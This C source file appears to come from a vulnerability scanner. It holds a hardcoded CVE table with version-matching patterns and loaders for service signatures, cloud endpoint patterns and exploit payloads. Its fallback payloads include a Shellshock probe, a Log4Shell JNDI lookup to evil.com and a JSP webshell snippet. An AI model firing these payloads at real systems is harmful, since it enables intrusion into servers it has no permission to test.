#include "../../include/core/scanner.h"
#include "../../include/network/network.h"

extern int raw_socket_fd;

static vulnerability_t hardcoded_vulns[] = {
    {"CVE-2024-6387", "OpenSSH regreSSHion", "Use-after-free vulnerability in OpenSSH server process", SEVERITY_CRITICAL, 8.1, "ssh", "OpenSSH_[89]\\.[0-7]", "https://nvd.nist.gov/vuln/detail/CVE-2024-6387"},
    {"CVE-2023-38408", "OpenSSH Remote Code Execution", "Privilege escalation in ssh-agent forwarding", SEVERITY_HIGH, 7.8, "ssh", "OpenSSH_[89]\\.[0-3]", "https://nvd.nist.gov/vuln/detail/CVE-2023-38408"},
    {"CVE-2021-44228", "Log4Shell", "Apache Log4j2 Remote Code Execution", SEVERITY_CRITICAL, 10.0, "http", "Apache.*[Ll]og4j", "https://nvd.nist.gov/vuln/detail/CVE-2021-44228"},
    {"CVE-2022-22965", "Spring4Shell", "Spring Core RCE via Data Binding", SEVERITY_CRITICAL, 9.8, "http", "Spring.*[Ff]ramework", "https://nvd.nist.gov/vuln/detail/CVE-2022-22965"},
    {"CVE-2017-5638", "Apache Struts2 RCE", "Content-Type parsing vulnerability", SEVERITY_CRITICAL, 10.0, "http", "Struts", "https://nvd.nist.gov/vuln/detail/CVE-2017-5638"},
    {"CVE-2014-6271", "Shellshock", "Bash environment variable injection", SEVERITY_CRITICAL, 10.0, "http", ".*", "https://nvd.nist.gov/vuln/detail/CVE-2014-6271"},
    {"CVE-2021-34527", "PrintNightmare", "Windows Print Spooler RCE", SEVERITY_CRITICAL, 8.8, "smb", "Microsoft.*Windows", "https://nvd.nist.gov/vuln/detail/CVE-2021-34527"},
    {"CVE-2019-0708", "BlueKeep", "Windows RDP RCE", SEVERITY_CRITICAL, 9.8, "rdp", "Microsoft.*Windows", "https://nvd.nist.gov/vuln/detail/CVE-2019-0708"},
    {"CVE-2017-0144", "EternalBlue", "Windows SMBv1 RCE", SEVERITY_CRITICAL, 8.1, "smb", "Microsoft.*Windows", "https://nvd.nist.gov/vuln/detail/CVE-2017-0144"},
    {"CVE-2020-1472", "Zerologon", "Netlogon elevation of privilege", SEVERITY_CRITICAL, 10.0, "netlogon", "Microsoft.*Windows", "https://nvd.nist.gov/vuln/detail/CVE-2020-1472"},
    {"CVE-2018-7600", "Drupalgeddon2", "Drupal Core RCE", SEVERITY_CRITICAL, 9.8, "http", "Drupal", "https://nvd.nist.gov/vuln/detail/CVE-2018-7600"},
    {"CVE-2019-19781", "Citrix ADC RCE", "Directory traversal leading to RCE", SEVERITY_CRITICAL, 9.8, "http", "Citrix.*NetScaler", "https://nvd.nist.gov/vuln/detail/CVE-2019-19781"},
    {"CVE-2021-26855", "ProxyLogon", "Exchange Server SSRF", SEVERITY_CRITICAL, 9.8, "http", "Microsoft.*Exchange", "https://nvd.nist.gov/vuln/detail/CVE-2021-26855"},
    {"CVE-2020-5902", "F5 BIG-IP RCE", "Traffic Management User Interface RCE", SEVERITY_CRITICAL, 9.8, "http", "F5.*BIG-IP", "https://nvd.nist.gov/vuln/detail/CVE-2020-5902"},
    {"CVE-2019-11510", "Pulse Secure VPN", "Arbitrary file reading", SEVERITY_CRITICAL, 10.0, "ssl-vpn", "Pulse.*Secure", "https://nvd.nist.gov/vuln/detail/CVE-2019-11510"},
    {"CVE-2018-13379", "Fortinet FortiOS", "Path traversal in SSL VPN", SEVERITY_HIGH, 7.5, "ssl-vpn", "FortiOS", "https://nvd.nist.gov/vuln/detail/CVE-2018-13379"},
    {"CVE-2021-22205", "GitLab RCE", "Image processing RCE", SEVERITY_CRITICAL, 10.0, "http", "GitLab", "https://nvd.nist.gov/vuln/detail/CVE-2021-22205"},
    {"CVE-2020-10189", "Zoho ManageEngine RCE", "Deserialization of untrusted data", SEVERITY_CRITICAL, 9.8, "http", "ManageEngine", "https://nvd.nist.gov/vuln/detail/CVE-2020-10189"},
    {"CVE-2019-18935", "Telerik UI RCE", "Insecure deserialization", SEVERITY_CRITICAL, 9.8, "http", "Telerik.*UI", "https://nvd.nist.gov/vuln/detail/CVE-2019-18935"},
    {"CVE-2020-0796", "SMBGhost", "Windows 10 SMBv3 RCE", SEVERITY_CRITICAL, 8.1, "smb", "Microsoft.*Windows.*10", "https://nvd.nist.gov/vuln/detail/CVE-2020-0796"},
    {"CVE-2019-7609", "Kibana RCE", "Arbitrary code execution in Timelion", SEVERITY_HIGH, 7.5, "http", "Kibana", "https://nvd.nist.gov/vuln/detail/CVE-2019-7609"},
    {"CVE-2020-11651", "SaltStack RCE", "Authentication bypass", SEVERITY_CRITICAL, 10.0, "salt", "SaltStack", "https://nvd.nist.gov/vuln/detail/CVE-2020-11651"},
    {"CVE-2018-1270", "Spring Data Commons RCE", "Malicious SPEL expression", SEVERITY_CRITICAL, 8.1, "http", "Spring.*Data", "https://nvd.nist.gov/vuln/detail/CVE-2018-1270"},
    {"CVE-2017-9248", "Telerik UI Upload", "Unrestricted file upload", SEVERITY_CRITICAL, 9.8, "http", "Telerik.*UI", "https://nvd.nist.gov/vuln/detail/CVE-2017-9248"},
    {"CVE-2021-21972", "VMware vCenter RCE", "Unauthorized file upload", SEVERITY_CRITICAL, 9.8, "http", "VMware.*vCenter", "https://nvd.nist.gov/vuln/detail/CVE-2021-21972"},
    {"CVE-2020-14882", "Oracle WebLogic RCE", "Authentication bypass", SEVERITY_CRITICAL, 9.8, "http", "WebLogic", "https://nvd.nist.gov/vuln/detail/CVE-2020-14882"},
    {"CVE-2019-2725", "Oracle WebLogic RCE", "Deserialization vulnerability", SEVERITY_CRITICAL, 9.8, "http", "WebLogic", "https://nvd.nist.gov/vuln/detail/CVE-2019-2725"},
    {"CVE-2018-2894", "Oracle WebLogic RCE", "Unrestricted upload of file", SEVERITY_HIGH, 7.5, "http", "WebLogic", "https://nvd.nist.gov/vuln/detail/CVE-2018-2894"},
    {"CVE-2020-14750", "Oracle WebLogic RCE", "T3/IIOP protocol handling", SEVERITY_CRITICAL, 9.8, "t3", "WebLogic", "https://nvd.nist.gov/vuln/detail/CVE-2020-14750"},
    {"CVE-2019-2618", "Oracle WebLogic XXE", "XML external entity injection", SEVERITY_HIGH, 7.5, "http", "WebLogic", "https://nvd.nist.gov/vuln/detail/CVE-2019-2618"}
};

int init_scanner(void) {
    vuln_db_size = sizeof(hardcoded_vulns) / sizeof(vulnerability_t);
    memcpy(vuln_database, hardcoded_vulns, sizeof(hardcoded_vulns));

    load_service_signatures("data/signatures/nmap-service-probes");
    load_exploit_payloads("data/payloads/exploit-db.txt");
    load_cloud_services("data/signatures/cloud-services.txt");

    return 0;
}

void cleanup_scanner(void) {
    if (raw_socket_fd >= 0) {
        close(raw_socket_fd);
    }
}

int load_vulnerability_database(const char *filename) {
    FILE *fp = fopen(filename, "r");
    if (!fp) {
        return vuln_db_size;
    }

    char line[2048];
    vuln_db_size = sizeof(hardcoded_vulns) / sizeof(vulnerability_t);
    memcpy(vuln_database, hardcoded_vulns, sizeof(hardcoded_vulns));

    while (fgets(line, sizeof(line), fp) && vuln_db_size < MAX_CVE_DB_SIZE) {
        if (line[0] == '#' || strlen(line) < 20) continue;

        char *cve = strtok(line, "|");
        char *title = strtok(NULL, "|");
        char *desc = strtok(NULL, "|");
        char *severity_str = strtok(NULL, "|");
        char *score_str = strtok(NULL, "|");
        char *service = strtok(NULL, "|");
        char *version_pattern = strtok(NULL, "|");
        char *exploit_url = strtok(NULL, "|\n");

        if (cve && title && desc && severity_str && score_str && service && version_pattern) {
            strncpy(vuln_database[vuln_db_size].cve_id, cve, 31);
            strncpy(vuln_database[vuln_db_size].title, title, 511);
            strncpy(vuln_database[vuln_db_size].description, desc, 2047);
            vuln_database[vuln_db_size].severity = atoi(severity_str);
            vuln_database[vuln_db_size].score = atof(score_str);
            strncpy(vuln_database[vuln_db_size].service, service, 127);
            strncpy(vuln_database[vuln_db_size].version_pattern, version_pattern, 255);
            if (exploit_url) {
                strncpy(vuln_database[vuln_db_size].exploit_url, exploit_url, 511);
            }
            vuln_db_size++;
        }
    }

    fclose(fp);
    return vuln_db_size;
}

int load_service_signatures(const char *filename) {
    FILE *fp = fopen(filename, "r");
    if (!fp) {
        sig_db_size = 0;

        strcpy(service_signatures[sig_db_size].signature, "SSH-2.0-OpenSSH");
        strcpy(service_signatures[sig_db_size].service_name, "openssh");
        strcpy(service_signatures[sig_db_size].version_regex, "OpenSSH_([0-9p.]+)");
        service_signatures[sig_db_size].port = 22;
        service_signatures[sig_db_size].protocol = 1;
        sig_db_size++;

        strcpy(service_signatures[sig_db_size].signature, "HTTP/1.[01] [0-9]+ ");
        strcpy(service_signatures[sig_db_size].service_name, "http");
        strcpy(service_signatures[sig_db_size].version_regex, "Server: ([^\r\n]+)");
        service_signatures[sig_db_size].port = 80;
        service_signatures[sig_db_size].protocol = 1;
        sig_db_size++;

        strcpy(service_signatures[sig_db_size].signature, "220.*FTP");
        strcpy(service_signatures[sig_db_size].service_name, "ftp");
        strcpy(service_signatures[sig_db_size].version_regex, "220 ([^\r\n]+)");
        service_signatures[sig_db_size].port = 21;
        service_signatures[sig_db_size].protocol = 1;
        sig_db_size++;

        return sig_db_size;
    }

    char line[2048];
    while (fgets(line, sizeof(line), fp) && sig_db_size < 10000) {
        if (line[0] == '#' || strlen(line) < 10) continue;

        char *signature = strtok(line, "|");
        char *service = strtok(NULL, "|");
        char *version_regex = strtok(NULL, "|");
        char *port_str = strtok(NULL, "|");
        char *protocol_str = strtok(NULL, "|\n");

        if (signature && service && version_regex && port_str && protocol_str) {
            strncpy(service_signatures[sig_db_size].signature, signature, MAX_SIGNATURE_SIZE - 1);
            strncpy(service_signatures[sig_db_size].service_name, service, 127);
            strncpy(service_signatures[sig_db_size].version_regex, version_regex, 255);
            service_signatures[sig_db_size].port = atoi(port_str);
            service_signatures[sig_db_size].protocol = atoi(protocol_str);
            sig_db_size++;
        }
    }

    fclose(fp);
    return sig_db_size;
}

int load_exploit_payloads(const char *filename) {
    FILE *fp = fopen(filename, "r");
    if (!fp) {
        payload_db_size = 0;

        strcpy(exploit_payloads[payload_db_size].payload, "() { :; }; echo vulnerable");
        strcpy(exploit_payloads[payload_db_size].description, "Shellshock bash CGI test");
        strcpy(exploit_payloads[payload_db_size].target_service, "http");
        exploit_payloads[payload_db_size].payload_type = 1;
        payload_db_size++;

        strcpy(exploit_payloads[payload_db_size].payload, "${jndi:ldap://evil.com/exploit}");
        strcpy(exploit_payloads[payload_db_size].description, "Log4Shell JNDI injection");
        strcpy(exploit_payloads[payload_db_size].target_service, "http");
        exploit_payloads[payload_db_size].payload_type = 2;
        payload_db_size++;

        strcpy(exploit_payloads[payload_db_size].payload, "<%java.lang.Runtime.getRuntime().exec(\"id\");%>");
        strcpy(exploit_payloads[payload_db_size].description, "JSP webshell injection");
        strcpy(exploit_payloads[payload_db_size].target_service, "http");
        exploit_payloads[payload_db_size].payload_type = 3;
        payload_db_size++;

        return payload_db_size;
    }

    char line[4096];
    while (fgets(line, sizeof(line), fp) && payload_db_size < 5000) {
        if (line[0] == '#' || strlen(line) < 10) continue;

        char *payload = strtok(line, "|");
        char *desc = strtok(NULL, "|");
        char *service = strtok(NULL, "|");
        char *type_str = strtok(NULL, "|\n");

        if (payload && desc && service && type_str) {
            strncpy(exploit_payloads[payload_db_size].payload, payload, MAX_PAYLOAD_SIZE - 1);
            strncpy(exploit_payloads[payload_db_size].description, desc, 511);
            strncpy(exploit_payloads[payload_db_size].target_service, service, 127);
            exploit_payloads[payload_db_size].payload_type = atoi(type_str);
            payload_db_size++;
        }
    }

    fclose(fp);
    return payload_db_size;
}

int load_cloud_services(const char *filename) {
    FILE *fp = fopen(filename, "r");
    if (!fp) {
        cloud_db_size = 0;

        strcpy(cloud_services[cloud_db_size].provider, "aws");
        strcpy(cloud_services[cloud_db_size].service_name, "ec2");
        strcpy(cloud_services[cloud_db_size].endpoint_pattern, ".*\\.compute\\.amazonaws\\.com");
        cloud_services[cloud_db_size].default_port = 80;
        strcpy(cloud_services[cloud_db_size].detection_method, "hostname");
        cloud_db_size++;

        strcpy(cloud_services[cloud_db_size].provider, "azure");
        strcpy(cloud_services[cloud_db_size].service_name, "vm");
        strcpy(cloud_services[cloud_db_size].endpoint_pattern, ".*\\.cloudapp\\.azure\\.com");
        cloud_services[cloud_db_size].default_port = 80;
        strcpy(cloud_services[cloud_db_size].detection_method, "hostname");
        cloud_db_size++;

        strcpy(cloud_services[cloud_db_size].provider, "gcp");
        strcpy(cloud_services[cloud_db_size].service_name, "compute");
        strcpy(cloud_services[cloud_db_size].endpoint_pattern, ".*\\.googleusercontent\\.com");
        cloud_services[cloud_db_size].default_port = 80;
        strcpy(cloud_services[cloud_db_size].detection_method, "hostname");
        cloud_db_size++;

        return cloud_db_size;
    }

    char line[1024];
    while (fgets(line, sizeof(line), fp) && cloud_db_size < 1000) {
        if (line[0] == '#' || strlen(line) < 10) continue;

        char *provider = strtok(line, "|");
        char *service = strtok(NULL, "|");
        char *pattern = strtok(NULL, "|");
        char *port_str = strtok(NULL, "|");
        char *method = strtok(NULL, "|\n");

        if (provider && service && pattern && port_str && method) {
            strncpy(cloud_services[cloud_db_size].provider, provider, 63);
            strncpy(cloud_services[cloud_db_size].service_name, service, 127);
            strncpy(cloud_services[cloud_db_size].endpoint_pattern, pattern, 255);
            cloud_services[cloud_db_size].default_port = atoi(port_str);
            strncpy(cloud_services[cloud_db_size].detection_method, method, 127);
            cloud_db_size++;
        }
    }

    fclose(fp);
    return cloud_db_size;
}